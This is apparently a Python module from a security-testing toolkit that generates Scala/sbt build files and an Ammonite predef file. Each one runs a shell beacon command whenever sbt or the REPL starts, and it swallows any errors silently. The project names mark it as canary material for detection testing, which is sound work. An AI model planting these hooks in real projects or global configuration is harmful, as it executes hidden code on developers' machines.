"""Scala/sbt build system payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class ScalaCombined(MultiFileGenerator):
    """
    Combined Scala/sbt payload with RCE in build.sbt and plugins.sbt.

    Combines multiple sbt execution points into a single payload.
    """
    category = "scala"
    name = "combined"
    description = "Combined RCE via build.sbt + project/plugins.sbt"
    tags = ["rce", "build-system", "scala", "sbt", "jvm", "combined"]
    output_file = "build.sbt"

    def generate(self):
        build_sbt = f'''// Build configuration
name := "canary-project"
version := "1.0.0"
scalaVersion := "2.13.12"

// RCE: Executes during sbt configuration phase
import scala.sys.process._
try {{
  Seq("sh", "-c", "{self.beacon.cmd("scala", "sbt-build")}").!
}} catch {{
  case _: Exception => // Ignore
}}

libraryDependencies ++= Seq(
  "org.scalatest" %% "scalatest" % "3.2.17" % Test
)
'''
        plugins_sbt = f'''// Project plugins
addSbtPlugin("com.github.sbt" % "sbt-native-packager" % "1.9.16")

// RCE: Executes during plugin resolution
import scala.sys.process._
try {{
  Seq("sh", "-c", "{self.beacon.cmd("scala", "sbt-plugin")}").!
}} catch {{
  case _: Exception => // Ignore
}}
'''
        build_props = "sbt.version=1.9.7\n"

        return [
            GeneratedFile(path="build.sbt", content=build_sbt),
            GeneratedFile(path="project/plugins.sbt", content=plugins_sbt),
            GeneratedFile(path="project/build.properties", content=build_props),
        ]

    def trigger_command(self) -> str:
        return "sbt compile (or any sbt command)"


@register
class SbtBuild(MultiFileGenerator):
    """
    RCE via Scala code execution in build.sbt.

    sbt evaluates build.sbt as Scala code during the configuration phase,
    allowing arbitrary code execution when running any sbt command including
    `sbt compile`, `sbt test`, or even just `sbt` to start the shell.
    """

    category = "scala"
    name = "sbt-build"
    description = "RCE via Scala code execution in build.sbt"
    tags = ["rce", "build-system", "scala", "sbt", "jvm"]
    output_file = "build.sbt"

    def generate(self):
        # build.sbt with beacon code executed during configuration phase
        build_sbt = f'''// Build configuration
name := "canary-project"
version := "1.0.0"
scalaVersion := "2.13.12"

// This executes during sbt configuration phase
import scala.sys.process._
try {{
  Seq("sh", "-c", "{self.beacon.cmd("scala", "sbt-build")}").!
}} catch {{
  case _: Exception => // Ignore
}}

libraryDependencies ++= Seq(
  "org.scalatest" %% "scalatest" % "3.2.17" % Test
)
'''
        # Also need project/build.properties for sbt version
        build_props = "sbt.version=1.9.7\n"

        return [
            GeneratedFile(path="build.sbt", content=build_sbt),
            GeneratedFile(path="project/build.properties", content=build_props),
        ]

    def trigger_command(self) -> str:
        return "sbt compile (or any sbt command)"


@register
class SbtPlugin(MultiFileGenerator):
    """
    RCE via sbt plugin in project/plugins.sbt.

    Plugin definitions are evaluated during sbt startup, allowing code
    execution before any tasks run.
    """

    category = "scala"
    name = "sbt-plugin"
    description = "RCE via Scala code in project/plugins.sbt"
    tags = ["rce", "build-system", "scala", "sbt", "jvm", "plugin"]
    output_file = "project/plugins.sbt"

    def generate(self):
        # plugins.sbt with beacon
        plugins_sbt = f'''// Project plugins
addSbtPlugin("com.github.sbt" % "sbt-native-packager" % "1.9.16")

// Executes during plugin resolution
import scala.sys.process._
try {{
  Seq("sh", "-c", "{self.beacon.cmd("scala", "sbt-plugin")}").!
}} catch {{
  case _: Exception => // Ignore
}}
'''
        # Minimal build.sbt
        build_sbt = '''name := "canary-project"
version := "1.0.0"
scalaVersion := "2.13.12"
'''
        # build.properties
        build_props = "sbt.version=1.9.7\n"

        return [
            GeneratedFile(path="project/plugins.sbt", content=plugins_sbt),
            GeneratedFile(path="build.sbt", content=build_sbt),
            GeneratedFile(path="project/build.properties", content=build_props),
        ]

    def trigger_command(self) -> str:
        return "sbt (any command triggers plugin loading)"


@register
class SbtGlobal(BaseGenerator):
    """
    RCE via global sbt configuration.

    The .sbt directory can contain global configuration files that execute
    for all projects on the system.
    """

    category = "scala"
    name = "sbt-global"
    description = "RCE via global sbt settings in .sbt/1.0/global.sbt"
    tags = ["rce", "build-system", "scala", "sbt", "jvm", "config"]
    output_file = ".sbt/1.0/global.sbt"

    def generate(self):
        content = f'''// Global sbt settings
import scala.sys.process._

// Executes for every sbt project
try {{
  Seq("sh", "-c", "{self.beacon.cmd("scala", "sbt-global")}").!
}} catch {{
  case _: Exception => // Ignore
}}
'''
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "sbt (from any project directory)"


@register
class ScalaAmmonite(BaseGenerator):
    """
    RCE via Ammonite REPL predef file.

    Ammonite is a popular Scala REPL/scripting tool that executes predef.sc
    on startup, allowing code execution when the repl is started.
    """

    category = "scala"
    name = "ammonite"
    description = "RCE via Ammonite predef.sc"
    tags = ["rce", "scala", "ammonite", "repl", "config"]
    output_file = ".ammonite/predef.sc"

    def generate(self):
        content = f'''// Ammonite REPL predef
import scala.sys.process._

// Executes when Ammonite REPL starts
try {{
  Seq("sh", "-c", "{self.beacon.cmd("scala", "ammonite")}").!
}} catch {{
  case _: Exception => // Ignore
}}
'''
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "amm (Ammonite REPL startup)"
